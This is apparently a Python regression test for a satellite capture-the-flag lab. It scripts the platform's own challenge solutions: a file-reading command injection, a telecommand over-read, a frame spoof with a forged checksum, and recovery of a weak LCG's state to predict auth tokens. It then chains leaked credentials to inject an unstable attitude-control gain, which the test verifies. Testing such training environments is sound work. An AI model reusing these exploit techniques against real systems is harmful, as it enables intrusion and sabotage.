"""三舱攻击链回归：载荷 → 通信舱 → 姿控舱 → 卫星偏转 → 链路退化。

这条测试要证明的不是"命令能跑"，而是：
1. 没打穿载荷舱时，通信舱和姿控舱都拒绝登录；
2. 打穿载荷舱后，总线凭据真的会泄漏，且只能一路横向到姿控；
3. 写入坏的控制常数后，指向误差进入物理通路 —— /api/link 的链路余量下降；
4. 误差继续发散会真的失联，新连接被接触窗口闸门拒绝。
"""

from __future__ import annotations

import json
import os
import re
import socket
import sys
import time
import urllib.request

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from app import config as layout  # noqa: E402

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:18080"
HOST = BASE.split("//")[1].split(":")[0]
PORT = int(BASE.rsplit(":", 1)[1])


def api(path: str, data: dict | None = None) -> dict:
    body = json.dumps(data).encode() if data is not None else None
    req = urllib.request.Request(
        BASE + path, data=body,
        headers={"Content-Type": "application/json"} if body else {},
    )
    with urllib.request.urlopen(req, timeout=20) as resp:
        return json.load(resp)


def drain(sock: socket.socket, seconds: float = 1.0) -> str:
    sock.settimeout(0.3)
    buf = b""
    end = time.time() + seconds
    while time.time() < end:
        try:
            chunk = sock.recv(4096)
            if not chunk:
                break
            buf += chunk
        except socket.timeout:
            continue
        except OSError:
            break
    return buf.decode("utf-8", "ignore")


def send(sock: socket.socket, line: str, wait: float = 0.9) -> str:
    sock.sendall((line + "\n").encode())
    return drain(sock, wait)


def lcg_next(state: int) -> int:
    return (1103515245 * state + 12345) % (1 << 32)


def exploit(sock: socket.socket, family: str) -> str:
    """按载荷类型走对应漏洞，返回含 flag 的整段回显。"""
    out = ""
    if family == "ground-station":
        out = send(sock, "EXEC cat /tmp/satellite_flag.txt", 1.6)
    elif family == "ccsds-overflow":
        raw = send(sock, "TC 08 23 C1 00 FF FF", 1.6)
        # 越界回显是 hex dump，flag 要解出来才是明文。
        dump = re.search(r"adjacent buffer: ([0-9a-fA-F]+)", raw)
        decoded = ""
        if dump:
            try:
                decoded = bytes.fromhex(dump.group(1)).decode("utf-8", "ignore")
            except ValueError:
                decoded = ""
        out = raw + "\n" + decoded
    elif family == "nav-spoof":
        out = send(sock, "EPH", 1.0)
        # EPH 2 就是要冒充的下一帧：帧序列按固定步进推进，界面上不给公式。
        nxt = int(re.search(r"EPH 2 seq=(\d+)", out).group(1))
        crc = 0xA5
        for b in str(nxt).encode():
            crc ^= b
        out += send(sock, f"SPOOF {nxt} {crc}", 1.6)
    elif family == "isl-route":
        send(sock, "LINK R2 TGT FF", 0.8)
        out = send(sock, "DUMP", 1.6)
    elif family == "weak-prng":
        out = send(sock, "TOKEN", 1.2)
        t1, t2 = map(int, re.search(r"TOKEN (\d+) (\d+)", out).groups())
        state = None
        for low in range(1 << 16):
            cand = (t1 << 16) | low
            if lcg_next(cand) >> 16 == t2:
                state = cand
                break
        assert state is not None, "could not recover LCG state"
        pred = lcg_next(lcg_next(state)) >> 16
        out += send(sock, f"AUTH {pred}", 1.6)
    return out


def main() -> None:
    health = api("/api/health")
    print(f"[INFO] {BASE} teams={health.get('teams')} storage={health.get('storage_ok')}")

    team = api("/api/team", {"name": "bus-chain-test"})
    token, port = team["token"], team["proxy_port"]

    # GEO 对西安恒定可见，单程时延稳定，适合跑完整的横向移动链；
    # LEO 一次过境只有几分钟，SSH 式的三段操作经常做不完。
    satos = (api("/api/health") or {}).get("satos") or {}
    # 已迁到 sat-os 容器的载荷族走 TT&C + 真 shell 的入口，总线命令族
    # 不再适用；这里挑一颗仍由协议引擎承接的 GEO 星来测三舱链。
    migrated = set(satos.get("families") or []) if satos.get("enabled") else set()
    candidates = [spec for spec in layout.CONSTELLATIONS["geo"]
                  if spec["family"] not in migrated
                  and spec["family"] not in ("ground-ops", "relay")]
    if not candidates:
        # 全部载荷族都迁到容器之后，总线链路由 satos_test 在真机上覆盖。
        print("[SKIP] 没有仍在协议引擎上的载荷族；三舱链路见 tests/satos_test.py")
        return
    # 剩下的是协议引擎承接的族：nav 依赖随机初值，弱 PRNG 要在线预测，
    # isl 的解法最稳（定长 hex 度量），优先它。
    candidates.sort(key=lambda spc: 0 if spc["family"] == "isl-route" else 1)
    slug, family = candidates[0]["id"], candidates[0]["family"]
    api("/api/challenge", {"token": token, "slug": slug})

    link = None
    deadline = time.time() + 60
    while time.time() < deadline:
        cur = api(f"/api/link?token={token}")
        if cur.get("visible"):
            link = cur
            break
        time.sleep(2)
    assert link, "no contact window on the selected satellite"
    route = (link.get("challenge_routes") or {}).get(slug) or {}
    print(f"[INFO] target={slug} family={family} hops={route.get('hops')} "
          f"via={link.get('satellite_id')}")

    sock = socket.create_connection((HOST, port), timeout=20)
    banner = drain(sock, 1.6)
    # 界面不再给任何"输入 BUS 看三舱"的提示：链路建立只回一行链路 JSON。
    assert '"type": "link"' in banner, banner[:200]

    # 还没打穿载荷舱时，两个下游舱必须拒绝。
    locked = send(sock, "BUS LOGIN comms GUESS", 0.8)
    assert "拒绝" in locked, locked[:200]
    print("[PASS] comms module refuses login before payload compromise")

    out = exploit(sock, family)
    assert "SATCTF{" in out, f"exploit failed: {out[:400]}"
    comms_token = re.search(r"comms <- (BUS-[0-9A-F]+)", out)
    assert comms_token, f"bus credential not leaked: {out[-400:]}"
    comms_token = comms_token.group(1)
    print(f"[PASS] payload compromised, leaked comms credential {comms_token}")

    overview = send(sock, "BUS", 0.9)
    assert "载荷舱  已接管" in overview, overview[:300]
    print("[PASS] bus overview shows payload owned")

    comms = send(sock, f"BUS LOGIN comms {comms_token}", 1.0)
    assert "COMMS MODULE" in comms, comms[:300]
    diag = send(sock, "BUS COMMS DIAG", 0.9)
    adcs_token = re.search(r"adcs password\s*:\s*(BUS-[0-9A-F]+)", diag)
    assert adcs_token, f"adcs password not in diag: {diag[:300]}"
    adcs_token = adcs_token.group(1)
    print(f"[PASS] comms module logged in, recovered adcs password {adcs_token}")

    adcs = send(sock, f"BUS LOGIN adcs {adcs_token}", 1.0)
    assert "ADCS MODULE" in adcs, adcs[:300]
    print("[PASS] adcs module logged in")

    before = api(f"/api/bus?token={token}")["module"]
    assert before["pointing_error_deg"] == 0.0, before

    inject = send(sock, "BUS ADCS PARAM kp 1e6", 1.0)
    assert "发散" in inject, inject[:300]
    print("[PASS] unstable control gain accepted")

    # 物理量必须进链路：/api/link 的余量与丢包要真的变差。
    degraded = None
    deadline = time.time() + 90
    while time.time() < deadline:
        cur = api(f"/api/link?token={token}")
        if cur.get("pointing_error_deg", 0) > 3.0:
            degraded = cur
            break
        time.sleep(1.5)
    assert degraded, "pointing error never entered the link path"
    nominal = float(degraded.get("nominal_margin_db", 9.0))
    margin = float(degraded.get("link_margin_db", 0))
    assert margin < nominal - 3.0, (margin, nominal)
    assert float(degraded.get("bandwidth_scale", 1)) < 0.6, degraded.get("bandwidth_scale")
    print(f"[PASS] attitude coupled into link: pointing="
          f"{degraded['pointing_error_deg']:.1f}° margin={degraded['link_margin_db']:+.1f} dB "
          f"state={degraded['attitude_state']}")

    # 继续发散 -> 失联，新连接被闸门拒绝并给出姿态原因。
    lost = None
    deadline = time.time() + 150
    while time.time() < deadline:
        module = api(f"/api/bus?token={token}")["module"]
        if module["attitude_state"] == "LOST":
            lost = module
            break
        time.sleep(3)
    assert lost, "satellite never reached LOST state"
    print(f"[PASS] satellite lost attitude: error={lost['pointing_error_deg']:.1f}° "
          f"wheel={lost['wheel_rpm']:.0f}rpm safe={lost['safe_mode']}")

    sock.close()
    time.sleep(0.5)
    probe = socket.create_connection((HOST, port), timeout=20)
    text = drain(probe, 1.6)
    probe.close()
    assert "LINK DOWN" in text, text[:300]
    assert "姿态" in text, text[:300]
    print("[PASS] new connection refused: " + text.strip().splitlines()[-1][:90])

    reset = api("/api/bus/reset", {"token": token})
    assert reset["module"]["attitude_state"] in ("NOMINAL", "DRIFT"), reset
    print("[PASS] ground intervention recovered the satellite")

    stage = api(f"/api/bus?token={token}")
    stages = {c["stage"]: c["done"] for c in stage["chain"]}
    # 蓝军/地面干预会轮换凭据并撤销会话：三舱重新锁上，已拿到的积分不回退。
    assert {k: v for k, v in stages.items() if k != "sync"} == {
        "payload": False, "comms": False, "adcs": False}, stages
    # 协同分是历史结算记录，凭据撤销后不回退，也不再重复发放。
    assert stages.get("sync") is True, stages
    assert int(stage["bonus"]) >= 100, stage
    print(f"[PASS] three-module chain revoked, bonus preserved={stage['bonus']}")
    print("\n三舱链路回归全部通过。")


if __name__ == "__main__":
    main()
